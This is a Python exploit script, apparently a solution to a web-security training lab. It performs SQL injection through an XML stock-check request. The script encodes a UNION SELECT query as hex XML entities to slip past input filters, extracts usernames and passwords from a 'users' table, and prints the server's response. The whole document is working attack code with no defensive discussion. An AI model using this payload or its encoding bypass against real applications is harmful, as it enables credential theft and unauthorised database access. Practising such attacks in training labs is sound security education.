"""
This script exploits an XML-based SQL injection vulnerability in a web application. It constructs an XML payload that includes a hex-encoded SQL query to retrieve the 
username and password from the 'users' table. The payload is then sent as a POST request to the vulnerable endpoint, and the response is printed to the console.
"""
import requests
import xml.etree.ElementTree as ET

session = requests.Session()
url = "https://0a59009704eb5bb0816fe33a00e9009a.web-security-academy.net"

query = "UNION SELECT username||'~'||password FROM users--"
hex_encoded = ";".join(f"&#x{hex(ord(c))}" for c in query)

payload = ET.Element("stockCheck")
ET.SubElement(payload, "productId").text = "1"
ET.SubElement(payload, "storeId").text = f"1 {hex_encoded};"
payload = ET.tostring(payload).replace(b"amp;#x0", b"#")

response = session.post(url+'/product/stock', data=payload, headers={"Content-Type": "application/xml"})
print(response.text)